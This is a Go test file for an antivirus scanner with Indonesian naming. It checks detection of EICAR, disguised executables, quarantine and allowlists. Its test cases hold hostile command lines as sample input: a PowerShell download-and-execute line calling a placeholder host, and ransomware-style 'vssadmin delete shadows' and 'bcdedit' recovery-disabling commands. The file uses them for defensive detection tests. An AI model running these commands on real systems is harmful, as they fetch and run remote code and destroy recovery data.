package mesin

import (
	"archive/zip"
	"bytes"
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"hanyajasa/antivirus/tanda"
)

// EICAR dirakit saat uji agar kode sumber sendiri tidak terdeteksi antivirus.
var eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-" + "ANTIVIRUS-TEST-FILE!$H+H*"

func pemindaiUji(t *testing.T) *Pemindai {
	b := BasisBaru()
	if _, rusak, err := b.Baca(strings.NewReader(tanda.Bawaan()), "bawaan"); err != nil || rusak != 0 {
		t.Fatalf("tanda bawaan: rusak=%d err=%v", rusak, err)
	}
	return PemindaiBaru(b)
}

func tulis(t *testing.T, dir, nama string, isi []byte) string {
	j := filepath.Join(dir, nama)
	os.MkdirAll(filepath.Dir(j), 0o755)
	if err := os.WriteFile(j, isi, 0o644); err != nil {
		t.Fatal(err)
	}
	return j
}

// folderUji berada di luar folder Temp agar heuristik lokasi (Temp/Startup, +10)
// tidak memengaruhi skor uji di Windows, tempat t.TempDir() ada di AppData\Local\Temp.
func folderUji(t *testing.T) string {
	d, err := os.MkdirTemp(".", "uji-")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.RemoveAll(d) })
	return d
}

func TestLokasiRawan(t *testing.T) {
	p := pemindaiUji(t)
	pe := append([]byte("MZ"), make([]byte, 64)...)
	for _, k := range []struct {
		jalur string
		skor  int
	}{
		{`C:\Users\a\AppData\Local\Temp\x\gambar.jpg`, 60},
		{`C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\gambar.jpg`, 60},
		{`D:\Foto\gambar.jpg`, 50},
	} {
		h := Hasil{}
		p.analisis(&h, "gambar.jpg", k.jalur, pe)
		if h.Skor != k.skor {
			t.Errorf("%s: skor %d, mau %d %v", k.jalur, h.Skor, k.skor, h.Alasan)
		}
	}
}

func TestDeteksi(t *testing.T) {
	p := pemindaiUji(t)
	d := folderUji(t)
	utf16 := func(s string) []byte {
		var o []byte
		for _, c := range []byte(s) {
			o = append(o, c, 0)
		}
		return o
	}
	var zbuf bytes.Buffer
	zw := zip.NewWriter(&zbuf)
	w, _ := zw.Create("folder/eicar.com")
	w.Write([]byte(eicar))
	zw.Close()
	pe := append([]byte("MZ"), bytes.Repeat([]byte{0x90}, 100)...)

	kasus := []struct {
		nama, tingkat, ancaman string
		isi                    []byte
	}{
		{"eicar.com", Berbahaya, "EICAR-Test-File", []byte(eicar)},
		{"eicar_spasi.txt", Berbahaya, "EICAR-Test-File", []byte(eicar + "\r\n")},
		{"arsip.zip", Berbahaya, "EICAR-Test-File (di dalam ZIP: folder/eicar.com)", zbuf.Bytes()},
		{"unduh.ps1", Mencurigakan, "Script.PowerShell.UnduhJalankan", []byte("IEX (New-Object Net.WebClient).DownloadString('http://x/a')")},
		{"tebus.bat", Mencurigakan, "Script.Ransomware.HapusShadow", []byte("vssadmin.exe Delete Shadows /all /quiet")},
		{"tebus2.bat", Berbahaya, "", []byte("vssadmin delete shadows /all\r\nbcdedit /set {default} recoveryenabled No")},
		{"pintasan.lnk", Mencurigakan, "Script.PowerShell.UnduhJalankan", append([]byte("L\x00\x00\x00"), utf16("powershell -c IEX(iwr x).DownloadString")...)},
		{"Faktur.pdf.exe", Mencurigakan, "Heur.ProgramMenyamar", nil}, // diisi pe di bawah sebagai .jpg
		{"foto.jpg", Bersih, "", []byte{0xFF, 0xD8, 0xFF, 0xE0}},
		{"catatan.txt", Bersih, "", []byte("powershell adalah shell. iex adalah alias. downloadstring disebut di sini.")},
		{"laporan_rlo\u202efdp.exe", Mencurigakan, "Heur.NamaTerbalik", pe},
	}
	kasus[7] = struct {
		nama, tingkat, ancaman string
		isi                    []byte
	}{"surat.pdf .exe", Bersih, "", pe} // ganda (45) saja belum cukup
	kasus = append(kasus, struct {
		nama, tingkat, ancaman string
		isi                    []byte
	}{"gambar.jpg", Bersih, "", pe}) // program menyamar (50) saja
	kasus = append(kasus, struct {
		nama, tingkat, ancaman string
		isi                    []byte
	}{"Invoice.pdf.scr", Berbahaya, "Program.Ransomware.HapusShadow", append([]byte("MZ"), []byte("vssadmin delete shadows /all")...)})

	for _, k := range kasus {
		h := p.PindaiBerkas(tulis(t, d, k.nama, k.isi))
		if h.Tingkat != k.tingkat || (k.ancaman != "" && h.Ancaman != k.ancaman) {
			t.Errorf("%s: dapat %s/%q skor %d %v, mau %s/%q", k.nama, h.Tingkat, h.Ancaman, h.Skor, h.Alasan, k.tingkat, k.ancaman)
		}
	}
}

func TestBasisTanpaGanda(t *testing.T) {
	b := BasisBaru()
	b.Baca(strings.NewReader(tanda.Bawaan()), "bawaan")
	n := b.Jumlah()
	b.Baca(strings.NewReader(tanda.Bawaan()), "unduhan")
	if b.Jumlah() != n {
		t.Fatalf("tanda ganda terhitung: %d lalu %d", n, b.Jumlah())
	}
}

func TestPengecualianDanHashAman(t *testing.T) {
	p := pemindaiUji(t)
	d := t.TempDir()
	j := tulis(t, d, "eicar.com", []byte(eicar))
	p.HashAman = func(s string) bool { return s == "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f" }
	if h := p.PindaiBerkas(j); h.Tingkat != Bersih {
		t.Fatalf("hash diizinkan tetap terdeteksi: %+v", h)
	}
	p.HashAman = nil
	p.Dikecualikan = func(x string) bool { return x == j }
	if h := p.PindaiBerkas(j); h.Tingkat != Dilewati {
		t.Fatalf("pengecualian tidak dipakai: %+v", h)
	}
}

func TestPindaiFolderDanKarantina(t *testing.T) {
	p := pemindaiUji(t)
	d := t.TempDir()
	tulis(t, d, "a/b/c/eicar.com", []byte(eicar))
	tulis(t, d, "a/bersih.txt", []byte("halo"))
	var ancam []Hasil
	n := 0
	if err := p.PindaiJalur(context.Background(), d, func(h Hasil) {
		n++
		if h.Ancam() {
			ancam = append(ancam, h)
		}
	}); err != nil {
		t.Fatal(err)
	}
	if n != 2 || len(ancam) != 1 {
		t.Fatalf("n=%d ancam=%d", n, len(ancam))
	}
	k := &Karantina{Dir: filepath.Join(d, "karantina")}
	it, err := k.Masukkan(ancam[0].Jalur, ancam[0].Ancaman, ancam[0].SHA256)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(ancam[0].Jalur); !os.IsNotExist(err) {
		t.Fatal("berkas asli masih ada")
	}
	acak, _ := os.ReadFile(filepath.Join(k.Dir, it.ID+".bin"))
	if bytes.Contains(acak, []byte("EICAR")) {
		t.Fatal("isi karantina tidak diacak")
	}
	if h := p.PindaiBerkas(filepath.Join(k.Dir, it.ID+".bin")); h.Ancam() {
		t.Fatal("berkas karantina masih terdeteksi")
	}
	if l := k.Daftar(); len(l) != 1 || l[0].ID != it.ID {
		t.Fatalf("daftar: %+v", l)
	}
	if _, err := k.Pulihkan("../x"); err == nil {
		t.Fatal("ID jahat diterima")
	}
	j, err := k.Pulihkan(it.ID)
	if err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(j); string(b) != eicar {
		t.Fatal("isi pulihan berbeda")
	}
	if len(k.Daftar()) != 0 {
		t.Fatal("karantina tidak kosong setelah dipulihkan")
	}
}

func TestPemantau(t *testing.T) {
	d := t.TempDir()
	tulis(t, d, "lama.txt", []byte("sudah ada"))
	dapat := make(chan string, 10)
	ctx, batal := context.WithCancel(context.Background())
	defer batal()
	p := &Pemantau{Folder: []string{d}, Interval: 50 * time.Millisecond, Berkas: func(j string) { dapat <- j }}
	go p.Jalankan(ctx)
	time.Sleep(120 * time.Millisecond)
	baru := tulis(t, d, "sub/unduhan.exe", []byte("MZ..."))
	tulis(t, d, "a/b/c/terlalu-dalam.txt", []byte("bukan program")) // program di kedalaman ini tetap diperiksa lewat kabar seketika
	select {
	case j := <-dapat:
		if j != baru {
			t.Fatalf("dapat %s", j)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("berkas baru tidak terdeteksi")
	}
	select {
	case j := <-dapat:
		t.Fatalf("tidak diharapkan: %s", j)
	case <-time.After(300 * time.Millisecond):
	}
}

func TestRilisResmiAman(t *testing.T) {
	isi := append([]byte("MZ"), []byte("vssadmin delete shadows /all")...)
	d := folderUji(t)
	j := tulis(t, d, "hjav.exe", isi)
	var z bytes.Buffer
	w := zip.NewWriter(&z)
	f, _ := w.Create("rilis/hjav.exe")
	f.Write(isi)
	w.Close()
	jz := tulis(t, d, "rilis.zip", z.Bytes())
	p := pemindaiUji(t)
	h := p.PindaiBerkas(j)
	if !h.Ancam() || !p.PindaiBerkas(jz).Ancam() {
		t.Fatalf("berkas uji seharusnya terdeteksi: %+v", h)
	}
	p.Basis().BacaAman("# komentar\r\n" + h.SHA256 + " hjav.exe\r\n")
	for _, x := range []string{j, jz} {
		if h := p.PindaiBerkas(x); h.Tingkat != Bersih {
			t.Errorf("rilis resmi terdeteksi: %+v", h)
		}
	}
	// berkas lain dengan pola yang sama harus tetap terdeteksi
	if h := p.PindaiBerkas(tulis(t, d, "lain.exe", append(isi, 'x'))); !h.Ancam() {
		t.Errorf("berkas tidak resmi lolos: %+v", h)
	}
	b := BasisBaru()
	b.BacaAman(tanda.Aman)
	if len(b.Aman) != 18 {
		t.Errorf("daftar aman bawaan: %d, mau 18", len(b.Aman))
	}
}
